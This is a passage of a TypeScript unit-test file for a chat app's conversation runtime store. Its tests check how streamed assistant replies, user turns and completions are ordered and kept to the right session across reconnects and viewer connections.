    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-leftover",
        role: "user",
        blocks: [{ type: "text", text: "finished before reconnect" }],
        timestamp: "2026-09-11T05:27:00.000Z",
      },
      "user-leftover"
    )
    runtimeActions.setLiveMessage(42, leftover, true)

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
      h.actions!.registerLiveSinks(TAB, {
        runtimeConversationId: 42,
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(42, message, isLive)
          return (
            useConversationRuntimeStore.getState().byConversationId.get(42)
              ?.liveMessage === message
          )
        },
      })
      expect(
        useConversationRuntimeStore.getState().byConversationId.get(42)
          ?.liveMessage
      ).toBe(leftover)

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "session_started",
              session_id: "sess-1",
            },
            status("owner-conn", 2, "connected"),
          ])
        )
        h.runAnimationFrame()
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(h.store!.getConnection(TAB)?.status).toBe("connected")
      expect(h.store!.getConnection(TAB)?.liveMessage).toBeNull()
      expect(runtime?.liveMessage).toBeNull()
      expect(runtime?.syncState).toBe("idle")
      expect(
        runtime?.localTurns.map((turn) => ({
          role: turn.role,
          blocks: turn.blocks,
        }))
      ).toEqual([
        {
          role: "user",
          blocks: [{ type: "text", text: "finished before reconnect" }],
        },
        {
          role: "assistant",
          blocks: [{ type: "text", text: "already finished on the backend" }],
        },
      ])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("does not retain a rejected durable alias for cold completion adoption", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    const virtualConversationId = -42
    runtimeActions.setExternalId(virtualConversationId, "sess-1")
    runtimeActions.setDbConversationId(virtualConversationId, 42)
    runtimeActions.appendOptimisticTurn(
      virtualConversationId,
      {
        id: "user-a",
        role: "user",
        blocks: [{ type: "text", text: "owner prompt A" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "user-a"
    )
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-b",
        role: "user",
        blocks: [{ type: "text", text: "other prompt B" }],
        timestamp: "2026-08-25T07:31:50.000Z",
      },
      "user-b"
    )
    const otherLive: LiveMessage = {
      id: "reply-b",
      role: "assistant",
      content: [{ type: "text", text: "other reply B" }],
      startedAt: 1_700_000_000_000,
    }
    runtimeActions.setLiveMessage(42, otherLive, true)

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
      const unregister = h.actions!.registerLiveSinks(TAB, {
        runtimeConversationId: virtualConversationId,
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(virtualConversationId, message, isLive)
          return (
            useConversationRuntimeStore
              .getState()
              .byConversationId.get(virtualConversationId)?.liveMessage ===
            message
          )
        },
      })

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "user_message",
              message_id: "user-a",
              blocks: [{ type: "text", text: "owner prompt A" }],
            },
            {
              connection_id: "owner-conn",
              seq: 2,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 3, "owner reply A"),
            {
              connection_id: "owner-conn",
              seq: 4,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })

      const completedConnection = h.store!.getConnection(TAB)
      expect(
        completedConnection?.acceptedCompletionRuntimeConversationIds
      ).toEqual([virtualConversationId])
      expect(
        useConversationRuntimeStore.getState().byConversationId.get(42)
          ?.liveMessage
      ).toBe(otherLive)

      unregister()
      runtimeActions.removeConversation(42)
      runtimeActions.setExternalId(42, "sess-1")
      const canonical = vi.fn((message: LiveMessage, isLive: boolean) => {
        runtimeActions.setLiveMessage(42, message, isLive)
        return true
      })
      h.actions!.registerLiveSinks(TAB, {
        runtimeConversationId: 42,
        canonical,
      })

      expect(canonical).not.toHaveBeenCalled()
      expect(
        useConversationRuntimeStore.getState().byConversationId.get(42)
          ?.localTurns
      ).toEqual([])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("orders a coalesced viewer user message before its completed reply", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    const { useAcpEvent } = await import("@/contexts/acp-connections-context")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")

    function ViewerRuntimeProbe() {
      const acpActions = useAcpActions()
      useEffect(
        () =>
          acpActions.registerLiveMessageSink(
            TAB,
            (message, isLive, deliveryIds) => {
              runtimeActions.setLiveMessage(42, message, isLive, deliveryIds)
            }
          ),
        [acpActions]
      )
      useAcpEvent((event) => {
        if (event.type !== "user_message") return
        const turn: import("@/lib/types").MessageTurn = {
          id: event.message_id,
          role: "user",
          blocks: event.blocks.map((block) =>
            block.type === "image"
              ? {
                  type: "image",
                  data: block.data,
                  mime_type: block.mime_type,
                  uri: null,
                }
              : { type: "text", text: block.text }
          ),
          timestamp: "2026-08-25T07:31:49.000Z",
        }
        runtimeActions.appendViewerUserTurn(42, turn)
      })
      return null
    }

    h.eventStreamValue = null
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "viewer-conn",
      event_seq: 0,
    })
    h.acpGetSessionSnapshot.mockResolvedValue({
      connection_id: "viewer-conn",
      event_seq: 0,
    } as LiveSessionSnapshot)
    h.denormalizeSnapshot.mockReturnValue(
      estimatorSnapshotPatch({
        connectionId: "viewer-conn",
        conversationId: 42,
        status: "connected",
        sessionId: "sess-1",
        eventSeq: 0,
      })
    )
    render(
      <AcpConnectionsProvider>
        <Probe />
        <ViewerRuntimeProbe />
      </AcpConnectionsProvider>
    )

    try {
      await act(async () => {
        await Promise.resolve()
        await Promise.resolve()
      })
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
      })
      expect(h.store!.getConnection(TAB)?.isViewer).toBe(true)

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "viewer-conn",
              seq: 1,
              type: "user_message",
              message_id: "viewer-user-1",
              blocks: [{ type: "text", text: "check this" }],
            },
            {
              connection_id: "viewer-conn",
              seq: 2,
              type: "status_changed",
              status: "prompting",
            },
            content("viewer-conn", 3, "viewer final answer"),
            {
              connection_id: "viewer-conn",
              seq: 4,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(runtime?.optimisticTurns).toEqual([])
      expect(
        runtime?.localTurns.map((turn) => ({
          id: turn.id,
          role: turn.role,
          blocks: turn.blocks,
        }))
      ).toEqual([
        {
          id: "viewer-user-1",
          role: "user",
          blocks: [{ type: "text", text: "check this" }],
        },
        {
          id: expect.any(String),
          role: "assistant",
          blocks: [{ type: "text", text: "viewer final answer" }],
        },
      ])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("orders a coalesced viewer user message before its user-stop reply", async () => {
    const {
      noteUserStopTurnOwnership,
      useConversationRuntimeStore,
      resetConversationRuntimeStore,
    } = await import("@/stores/conversation-runtime-store")
    const { useAcpEvent } = await import("@/contexts/acp-connections-context")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    noteUserStopTurnOwnership(42)

    function ViewerRuntimeProbe() {
      const acpActions = useAcpActions()
      useEffect(
        () =>
          acpActions.registerLiveSinks(TAB, {
            runtimeConversationId: 42,
            canonical: (message, isLive, deliveryIds) => {
              runtimeActions.setLiveMessage(42, message, isLive, deliveryIds)
              return (
                useConversationRuntimeStore.getState().byConversationId.get(42)
                  ?.liveMessage === message
              )
            },
          }),
        [acpActions]
      )
      useAcpEvent((event) => {
        if (event.type !== "user_message") return
        runtimeActions.appendViewerUserTurn(42, {
          id: event.message_id,
          role: "user",
          blocks: event.blocks.map((block) =>
            block.type === "image"
              ? {
                  type: "image",
                  data: block.data,
                  mime_type: block.mime_type,
                  uri: null,
                }
              : { type: "text", text: block.text }
          ),
          timestamp: "2026-08-25T07:31:49.000Z",
        })
      })
      return null
    }

    h.eventStreamValue = null
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "viewer-conn",
      event_seq: 0,
    })
    h.acpGetSessionSnapshot.mockResolvedValue({
      connection_id: "viewer-conn",
      event_seq: 0,
    } as LiveSessionSnapshot)
    h.denormalizeSnapshot.mockReturnValue(
      estimatorSnapshotPatch({
        connectionId: "viewer-conn",
        conversationId: 42,
        status: "connected",
        sessionId: "sess-1",
        eventSeq: 0,
      })
    )
    render(
      <AcpConnectionsProvider>
        <Probe />
        <ViewerRuntimeProbe />
      </AcpConnectionsProvider>
    )

    try {
      await act(async () => {
        await Promise.resolve()
        await Promise.resolve()
      })
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
      })

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "viewer-conn",
              seq: 1,
              type: "user_message",
              message_id: "viewer-user-stop",
              blocks: [{ type: "text", text: "cancel this" }],
            },
            {
              connection_id: "viewer-conn",
              seq: 2,
              type: "status_changed",
              status: "prompting",
            },
            content("viewer-conn", 3, "partial answer"),
            {
              connection_id: "viewer-conn",
              seq: 4,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "cancelled",
              mark_awaiting_reply: false,
              termination_source: "user_stop",
              provider_turn_id: null,
            },
          ])
        )
        h.runAnimationFrame()
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(
        runtime?.localTurns.map((turn) => ({
          id: turn.id,
          role: turn.role,
          blocks: turn.blocks,
          outcome: turn.outcome,
        }))
      ).toEqual([
        {
          id: "viewer-user-stop",
          role: "user",
          blocks: [{ type: "text", text: "cancel this" }],
          outcome: undefined,
        },
        {
          id: expect.any(String),
          role: "assistant",
          blocks: [{ type: "text", text: "partial answer" }],
          outcome: {
            status: "interrupted",
            stop_reason: "cancelled",
            source: "user_stop",
            provider_turn_id: null,
          },
        },
      ])
      expect(runtime?.optimisticTurns).toEqual([])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("promotes an earlier completion without pairing it with a later turn", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-a",
        role: "user",
        blocks: [{ type: "text", text: "turn A" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "turn-a"
    )

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 2, "answer A"),
            {
              connection_id: "owner-conn",
              seq: 3,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
            status("owner-conn", 4, "connected"),
            status("owner-conn", 5, "prompting"),
            content("owner-conn", 6, "answer B in progress"),
          ])
        )
        h.runAnimationFrame()
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(
        runtime?.localTurns.map((turn) => ({
          role: turn.role,
          blocks: turn.blocks,
        }))
      ).toEqual([
        { role: "user", blocks: [{ type: "text", text: "turn A" }] },
        { role: "assistant", blocks: [{ type: "text", text: "answer A" }] },
      ])
      expect(runtime?.optimisticTurns).toEqual([])
      expect(runtime?.syncState).toBe("idle")
      expect(h.store!.getConnection(TAB)?.liveMessage?.content).toEqual([
        { type: "text", text: "answer B in progress" },
      ])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("uses the last of two terminal completions in one frame", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-a",
        role: "user",
        blocks: [{ type: "text", text: "turn A" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "turn-a"
    )

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
      h.actions!.registerLiveMessageSink(TAB, (message, isLive) => {
        runtimeActions.setLiveMessage(42, message, isLive)
      })
      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 2, "answer A"),
            {
              connection_id: "owner-conn",
              seq: 3,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })
      runtimeActions.appendOptimisticTurn(
        42,
        {
          id: "user-b",
          role: "user",
          blocks: [{ type: "text", text: "turn B" }],
          timestamp: "2026-08-25T07:31:50.000Z",
        },
        "turn-b"
      )

      act(() => {
        h.emitDesktopBatch(
          batch(2, [
            {
              connection_id: "owner-conn",
              seq: 4,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
            {
              connection_id: "owner-conn",
              seq: 5,
              type: "user_message",
              message_id: "user-b",
              blocks: [{ type: "text", text: "turn B" }],
            },
            {
              connection_id: "owner-conn",
              seq: 6,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 7, "answer B"),
            {
              connection_id: "owner-conn",
              seq: 8,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(
        runtime?.localTurns.map((turn) => ({
          role: turn.role,
          blocks: turn.blocks,
        }))
      ).toEqual([
        { role: "user", blocks: [{ type: "text", text: "turn A" }] },
        { role: "assistant", blocks: [{ type: "text", text: "answer A" }] },
        { role: "user", blocks: [{ type: "text", text: "turn B" }] },
        { role: "assistant", blocks: [{ type: "text", text: "answer B" }] },
      ])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("promotes the next turn when the previous turn was published in an earlier frame", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-a",
        role: "user",
        blocks: [{ type: "text", text: "turn A" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "turn-a"
    )

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
      h.actions!.registerLiveMessageSink(TAB, (message, isLive) => {
        runtimeActions.setLiveMessage(42, message, isLive)
        return (
          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.liveMessage === message
        )
      })

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 2, "answer A"),
          ])
        )
        h.runAnimationFrame()
      })
      act(() => {
        h.emitDesktopBatch(
          batch(2, [
            {
              connection_id: "owner-conn",
              seq: 3,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
            {
              connection_id: "owner-conn",
              seq: 4,
              type: "user_message",
              message_id: "user-b",
              blocks: [{ type: "text", text: "turn B" }],
            },
            {
              connection_id: "owner-conn",
              seq: 5,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 6, "answer B"),
            {
              connection_id: "owner-conn",
              seq: 7,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(
        runtime?.localTurns.map((turn) => ({
          role: turn.role,
          blocks: turn.blocks,
        }))
      ).toEqual([
        { role: "user", blocks: [{ type: "text", text: "turn A" }] },
        { role: "assistant", blocks: [{ type: "text", text: "answer A" }] },
        { role: "user", blocks: [{ type: "text", text: "turn B" }] },
        { role: "assistant", blocks: [{ type: "text", text: "answer B" }] },
      ])
      expect(runtime?.optimisticTurns).toEqual([])
      expect(runtime?.liveMessage).toBeNull()
      const completedConnection = h.store!.getConnection(TAB)
      expect(completedConnection?.liveMessage).toEqual(
        expect.objectContaining({ id: expect.any(String) })
      )
      expect(completedConnection?.acceptedCompletionMessageId).toBe(
        completedConnection?.liveMessage?.id
      )
      expect(
        completedConnection?.acceptedCompletionRuntimeConversationIds
      ).toEqual([42])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("promotes two previously unprocessed turn boundaries in one frame", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-a",
        role: "user",
        blocks: [{ type: "text", text: "turn A" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "turn-a"
    )

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
      h.actions!.registerLiveMessageSink(TAB, (message, isLive) => {
        runtimeActions.setLiveMessage(42, message, isLive)
        return (
          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.liveMessage === message
        )
      })

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 2, "answer A"),
            {
              connection_id: "owner-conn",
              seq: 3,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
            {
              connection_id: "owner-conn",
              seq: 4,
              type: "user_message",
              message_id: "user-b",
              blocks: [{ type: "text", text: "turn B" }],
            },
            {
              connection_id: "owner-conn",
              seq: 5,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 6, "answer B"),
            {
              connection_id: "owner-conn",
              seq: 7,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(
        runtime?.localTurns.map((turn) => ({
          role: turn.role,
          blocks: turn.blocks,
        }))
      ).toEqual([
        { role: "user", blocks: [{ type: "text", text: "turn A" }] },
        { role: "assistant", blocks: [{ type: "text", text: "answer A" }] },
        { role: "user", blocks: [{ type: "text", text: "turn B" }] },
        { role: "assistant", blocks: [{ type: "text", text: "answer B" }] },
      ])
      expect(runtime?.optimisticTurns).toEqual([])
      expect(runtime?.liveMessage).toBeNull()
      const completedConnection = h.store!.getConnection(TAB)
      expect(completedConnection?.liveMessage).toEqual(
        expect.objectContaining({ id: expect.any(String) })
      )
      expect(completedConnection?.acceptedCompletionMessageId).toBe(
        completedConnection?.liveMessage?.id
      )
      expect(
        completedConnection?.acceptedCompletionRuntimeConversationIds
      ).toEqual([42])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("does not authorize retained completion without connection session identity", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    const { useAcpEvent } = await import("@/contexts/acp-connections-context")
    const rawSeqs: number[] = []
    function RawProbe() {
      useAcpEvent((event) => rawSeqs.push(event.seq))
      return null
    }
    resetConversationRuntimeStore()
    useAppWorkspaceStore
      .getState()
      .applyConversationUpsert(
        makeSummary({ id: 42, external_id: "expected-session" })
      )

    try {
      h.eventStreamValue = null
      h.acpConnect.mockResolvedValue("owner-conn")
      await mountProvider(<RawProbe />)
      await act(async () => {
        await Promise.resolve()
        await Promise.resolve()
        await h.actions!.connect(TAB, "claude_code", "/work", undefined, 42)
      })

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 2, "reply with unknown session"),
          ])
        )
        h.runAnimationFrame()
      })
      expect(h.store!.getConnection(TAB)).toMatchObject({
        status: "prompting",
        sessionId: null,
      })

      act(() => {
        h.emitDesktopBatch(
          batch(2, [
            {
              connection_id: "owner-conn",
              seq: 3,
              type: "turn_complete",
              session_id: "other-session",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })

      expect(h.store!.getConnection(TAB)).toMatchObject({
        status: "prompting",
        lastAppliedSeq: 3,
        acceptedCompletionMessageId: null,
        acceptedCompletionRuntimeConversationIds: null,
      })
      expect(rawSeqs).toContain(3)

      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "expected-session")
      h.actions!.registerLiveSinks(TAB, {
        runtimeConversationId: 42,
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(42, message, isLive)
          return true
        },
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(runtime?.localTurns).toEqual([])
      expect(runtime?.liveMessage?.content).toEqual([
        { type: "text", text: "reply with unknown session" },
      ])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it.each([
    ["turn_complete", "empty"],
    ["turn_complete", "prefix"],
    ["checkpoint", "empty"],
    ["checkpoint", "prefix"],
  ] as const)(
    "isolates another session's %s from a runtime with %s content",
    async (boundary, contentKind) => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess-1")
      runtimeActions.setExternalId(5087, "unrelated-session")
      const unrelatedMessage: LiveMessage = {
        id: "acp:unrelated-conn:2",
        role: "assistant",
        startedAt: Date.now(),
        content:
          contentKind === "empty" ? [] : [{ type: "text", text: "Review" }],
      }
      runtimeActions.setLiveMessage(5087, unrelatedMessage, true)
      const unrelatedBefore = useConversationRuntimeStore
        .getState()
        .byConversationId.get(5087)

      try {
        await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
        h.actions!.registerLiveSinks(TAB, {
          runtimeConversationId: 42,
          canonical: (message, isLive) => {
            runtimeActions.setLiveMessage(42, message, isLive)
            return true
          },
        })
        act(() => {
          h.emitDesktopBatch(
            batch(1, [
              {
                connection_id: "owner-conn",
                seq: 1,
                type: "session_started",
                session_id: "sess-1",
              },
              status("owner-conn", 2, "prompting"),
              content("owner-conn", 3, "Review from another session"),
            ])
          )
          h.runAnimationFrame()
        })
        act(() => {
          h.emitDesktopBatch(
            batch(2, [
              boundary === "checkpoint"
                ? status("owner-conn", 4, "connected")
                : {
                    connection_id: "owner-conn",
                    seq: 4,
                    type: "turn_complete",
                    session_id: "sess-1",
                    stop_reason: "end_turn",
                    mark_awaiting_reply: false,
                  },
            ])
          )
          h.runAnimationFrame()
        })

        expect(
          useConversationRuntimeStore.getState().byConversationId.get(5087)
        ).toBe(unrelatedBefore)
        const owner = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
        expect(owner?.liveMessage).toBeNull()
        expect(owner?.localTurns.map((turn) => turn.blocks)).toEqual([
          [{ type: "text", text: "Review from another session" }],
        ])
        if (boundary === "turn_complete") {
          expect(
            h.store!.getConnection(TAB)
              ?.acceptedCompletionRuntimeConversationIds
          ).toEqual([42])
        }
      } finally {
        resetConversationRuntimeStore()
      }
    }
  )

  it("does not complete a runtime from another session", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    const { createLiveTranscriptFrameSink, liveTranscriptStore } =
      await import("@/stores/live-transcript-store")
    const { useAcpEvent } = await import("@/contexts/acp-connections-context")
    const rawSeqs: number[] = []
    function RawProbe() {
      useAcpEvent((event) => rawSeqs.push(event.seq))
      return null
    }
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-1",
        role: "user",
        blocks: [{ type: "text", text: "keep this in flight" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "turn-1"
    )

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 42, <RawProbe />)
      h.actions!.registerLiveSinks(TAB, {
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(42, message, isLive)
          return (
            useConversationRuntimeStore.getState().byConversationId.get(42)
              ?.liveMessage === message
          )
        },
        transcript: createLiveTranscriptFrameSink(42, "owner-conn"),
      })

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "session_started",
              session_id: "sess-1",
            },
            {
              connection_id: "owner-conn",
              seq: 2,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 3, "wrong-session reply"),
            {
              connection_id: "owner-conn",
              seq: 4,
              type: "turn_complete",
              session_id: "other-session",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(runtime?.localTurns).toEqual([])
      expect(runtime?.optimisticTurns.map((turn) => turn.id)).toEqual([
        "user-1",
      ])
      expect(runtime?.liveMessage?.content).toEqual([
        { type: "text", text: "wrong-session reply" },
      ])
      expect(runtime?.syncState).toBe("awaiting_persist")
      expect(liveTranscriptStore.getConversation(42)?.status).toBe("streaming")
      expect(h.store!.getConnection(TAB)).toMatchObject({
        status: "prompting",
        lastAppliedSeq: 4,
        acceptedCompletionMessageId: null,
        acceptedCompletionRuntimeConversationIds: null,
      })
      expect(rawSeqs).toContain(4)

      act(() => {
        h.emitDesktopBatch(
          batch(2, [content("owner-conn", 5, " + still live")])
        )
        h.runAnimationFrame()
      })

      expect(
        useConversationRuntimeStore.getState().byConversationId.get(42)
          ?.liveMessage?.content
      ).toEqual([{ type: "text", text: "wrong-session reply + still live" }])
      expect(h.store!.getConnection(TAB)).toMatchObject({
        status: "prompting",
        lastAppliedSeq: 5,
      })
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("rejects a terminal when an exact-live runtime owns another session", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    const { useAcpEvent } = await import("@/contexts/acp-connections-context")
    const rawSeqs: number[] = []
    function RawProbe() {
      useAcpEvent((event) => rawSeqs.push(event.seq))
      return null
    }
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "owned-session")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-1",
        role: "user",
        blocks: [{ type: "text", text: "keep this in flight" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "turn-1"
    )

    try {
      await mountDesktopOwner(
        "owner-conn",
        TAB,
        "requested-session",
        42,
        <RawProbe />
      )
      h.actions!.registerLiveMessageSink(TAB, (message, isLive) => {
        runtimeActions.setLiveMessage(42, message, isLive)
        return (
          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.liveMessage === message
        )
      })

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 2, "owned reply"),
          ])
        )
        h.runAnimationFrame()
      })

      const connectionLive = h.store!.getConnection(TAB)?.liveMessage
      expect(h.store!.getConnection(TAB)?.sessionId).toBeNull()
      expect(
        useConversationRuntimeStore.getState().byConversationId.get(42)
          ?.liveMessage
      ).toBe(connectionLive)

      act(() => {
        h.emitDesktopBatch(
          batch(2, [
            {
              connection_id: "owner-conn",
              seq: 3,
              type: "turn_complete",
              session_id: "other-session",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ])
        )
        h.runAnimationFrame()
      })

      expect(h.store!.getConnection(TAB)).toMatchObject({
        status: "prompting",
        lastAppliedSeq: 3,
      })
      expect(rawSeqs).toContain(3)

      act(() => {
        h.emitDesktopBatch(
          batch(3, [content("owner-conn", 4, " + still live")])
        )
        h.runAnimationFrame()
      })

      expect(
        useConversationRuntimeStore.getState().byConversationId.get(42)
          ?.liveMessage?.content
      ).toEqual([{ type: "text", text: "owned reply + still live" }])
      expect(h.store!.getConnection(TAB)?.status).toBe("prompting")
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("does not let a delayed user-stop completion consume the next turn", async () => {
    const {
      noteUserStopTurnOwnership,
      useConversationRuntimeStore,
      resetConversationRuntimeStore,
    } = await import("@/stores/conversation-runtime-store")
    const { createLiveTranscriptFrameSink, liveTranscriptStore } =
      await import("@/stores/live-transcript-store")
    const { useAcpEvent } = await import("@/contexts/acp-connections-context")
    const rawSeqs: number[] = []
    function RawProbe() {
      useAcpEvent((event) => rawSeqs.push(event.seq))
      return null
    }
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
